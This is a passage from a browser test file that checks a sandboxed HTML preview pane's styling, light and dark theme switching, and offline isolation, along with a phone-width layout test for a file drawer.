          heading: 'rgb(255, 196, 0)',
          cards: 1,
        });
        expect(await probeStyles(harness.page)).toEqual(probeBefore);

        // In-page fragment links scroll the frame — no request, no navigation away.
        await harness.page.frameLocator('#doc').locator('#jump').click();
        await expect
          .poll(() => harness.frame().evaluate(() => window.scrollY))
          .toBeGreaterThan(1000);
        expect(harness.frame().url()).toBe('about:srcdoc#details');

        // Switching documents applies the second one's design and drops the first's.
        await harness.page.evaluate(
          (next) =>
            (window as unknown as { __swapDocument: (s: string) => void }).__swapDocument(next),
          build(REPORT_B),
        );
        await expect.poll(() => harness.frame().evaluate(() => document.title)).toBe('Report B');
        expect(await computedStyles(harness.frame())).toEqual({
          title: 'Report B',
          background: 'rgb(250, 250, 245)',
          color: 'rgb(20, 20, 20)',
          font: '"Courier New", monospace',
          heading: 'rgb(0, 102, 204)',
          cards: 0,
        });
        expect(await probeStyles(harness.page)).toEqual(probeBefore);

        await settle(harness.page, 200);
        await expectAppUntouched(harness);
      } finally {
        await harness.context.close();
      }
    });
  }

  it("gives an unstyled document readable type on the browser's own canvas and ink", async () => {
    const harness = await openPreview(
      build('<h1 id="title">Export</h1><table><tr><td>1</td></tr></table>'),
      'dark',
    );
    try {
      expect(await computedStyles(harness.frame())).toMatchObject({
        background: 'rgba(0, 0, 0, 0)',
        color: 'rgb(0, 0, 0)',
        heading: 'rgb(0, 0, 0)',
        font: 'system-ui, sans-serif',
      });
      await settle(harness.page, 200);
      await expectAppUntouched(harness);
    } finally {
      await harness.context.close();
    }
  });

  it('isolates adaptive documents on a light canvas by default in dark mode and switches to dark on demand', async () => {
    const bundle = await bundlePane();
    const css = readFileSync(path.resolve(__dirname, '../src/styles.css'), 'utf8').replace(
      /^@import .*$/gm,
      '',
    );
    parentHtml = `<!DOCTYPE html><link rel="icon" href="data:,"><style>${css}</style>
      <div id="root" style="width: 960px"></div>`;
    requests.length = 0;
    parentLoads = 0;
    const context = await browser.newContext({
      viewport: { width: 1280, height: 800 },
      colorScheme: 'dark',
    });
    try {
      const page = await context.newPage();
      await page.goto(`${origin}/parent`);
      const network: string[] = [];
      await context.route('**/*', (route) => {
        network.push(route.request().url());
        return route.continue();
      });
      const adaptiveSource = `<!DOCTYPE html><html><head><title>Adaptive</title><style>
        :root { color-scheme: light dark; background: rgb(250, 250, 250); color: rgb(20, 25, 31); }
        @media (prefers-color-scheme: dark) {
          :root { background: rgb(18, 31, 43); color: rgb(241, 243, 245); }
        }
      </style></head><body><h1 id="title">Adaptive</h1></body></html>`;
      await page.evaluate((html) => {
        (window as unknown as { report: string }).report = html;
      }, adaptiveSource);
      await page.addScriptTag({ content: bundle });
      const iframe = page.getByTitle('Adaptive — HTML preview');
      await page.frameLocator('.html-preview-frame').locator('#title').waitFor();
      const frame = () => page.frames().find((child) => child.parentFrame() === page.mainFrame())!;

      // Even in a dark browser/app theme, the preview defaults to Light with a light frame canvas.
      expect(await iframe.getAttribute('sandbox')).toBe('');
      expect(await iframe.getAttribute('data-scheme')).toBe('light');
      expect(await iframe.evaluate((el) => getComputedStyle(el).backgroundColor)).toBe(
        'rgb(255, 255, 255)',
      );
      expect(
        await frame().evaluate(() => ({
          bg: getComputedStyle(document.documentElement).backgroundColor,
          color: getComputedStyle(document.documentElement).color,
        })),
      ).toEqual({ bg: 'rgb(250, 250, 250)', color: 'rgb(20, 25, 31)' });

      // Toggling Dark activates the document's dark theme cleanly.
      await page.getByRole('button', { name: 'Dark', exact: true }).click();
      await expect
        .poll(() =>
          frame().evaluate(() => getComputedStyle(document.documentElement).backgroundColor),
        )
        .toBe('rgb(18, 31, 43)');
      expect(await iframe.getAttribute('data-scheme')).toBe('dark');
      expect(await frame().evaluate(() => getComputedStyle(document.documentElement).color)).toBe(
        'rgb(241, 243, 245)',
      );

      // Switching back to Light restores the light theme.
      await page.getByRole('button', { name: 'Light', exact: true }).click();
      await expect
        .poll(() =>
          frame().evaluate(() => getComputedStyle(document.documentElement).backgroundColor),
        )
        .toBe('rgb(250, 250, 250)');

      // A dual color-scheme document with no explicit background gets a light canvas
      // and dark ink by default, never inheriting the dark app canvas.
      await page.evaluate(() => {
        (window as unknown as { report: string }).report =
          '<!DOCTYPE html><html><head><title>Canvas</title><style>:root { color-scheme: light dark; }</style></head><body><h1 id="title">No bg</h1></body></html>';
      });
      await page.addScriptTag({ content: bundle });
      await page.frameLocator('.html-preview-frame').locator('#title').waitFor();
      expect(
        await frame().evaluate(() => ({
          scheme: getComputedStyle(document.documentElement).colorScheme,
          ink: getComputedStyle(document.getElementById('title')!).color,
        })),
      ).toEqual({ scheme: 'light', ink: 'rgb(0, 0, 0)' });

      // An explicitly dark single-scheme document keeps its own dark design and shows no toggle.
      await page.evaluate((html) => {
        (window as unknown as { report: string }).report = html;
      }, REPORT_A);
      await page.addScriptTag({ content: bundle });
      await page.frameLocator('.html-preview-frame').locator('#title').waitFor();
      expect(await page.getByRole('group', { name: 'Preview theme' }).count()).toBe(0);
      expect(await frame().evaluate(() => getComputedStyle(document.body).backgroundColor)).toBe(
        'rgb(16, 32, 48)',
      );

      expect(network).toEqual([]);
      expect(requests).toEqual([]);
    } finally {
      await context.close();
    }
  });
});

describe('app layout on a phone (real Chromium)', () => {
  it('opens the files as a drawer over the page and never scrolls sideways', async () => {
    const bundle = await bundleViewer(`
      import { createRoot } from 'react-dom/client';
      import { MemoryRouter } from 'react-router-dom';
      import { App } from '../src/App';
      createRoot(document.getElementById('root')).render(<MemoryRouter><App /></MemoryRouter>);
    `);
    // Without the web fonts: this test stays offline.
    const css = readFileSync(path.resolve(__dirname, '../src/styles.css'), 'utf8').replace(
      /^@import .*$/gm,
      '',
    );
    parentHtml =
      '<!DOCTYPE html><meta name="viewport" content="width=device-width">' +
      '<link rel="icon" href="data:,"><div id="root"></div>';
    const context = await browser.newContext({
      viewport: { width: 390, height: 780 },
      reducedMotion: 'reduce',
    });
    try {
      const page = await context.newPage();
      await page.goto(`${origin}/parent`);
      const note = { path: 'index.md', name: 'index.md', format: 'markdown', isDirectory: false };
      await context.route('**/*', (route) => {
        const { pathname } = new URL(route.request().url());
        const data =
          pathname === '/api/tree'
            ? [note]
            : pathname === '/api/file'
              ? { ...note, content: '# Hello' }
              : [];
        return route.fulfill({ json: { success: true, data } });
      });
      await page.addStyleTag({ content: css });
      await page.addScriptTag({ content: bundle });

      const file = page.getByRole('treeitem', { name: /index\.md/ });
      const trigger = page.getByRole('button', { name: 'Open sidebar' });
      await trigger.waitFor();
      expect(await file.count()).toBe(0); // closed: hidden from everyone, not just off-screen
      await trigger.click();
      await file.click();
      await page.getByRole('heading', { name: 'Hello' }).waitFor();
      await file.waitFor({ state: 'hidden' }); // picking a file closes the drawer
      expect(
        await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth),
      ).toBeLessThanOrEqual(0);
    } finally {
      await context.close();
    }
  });
});
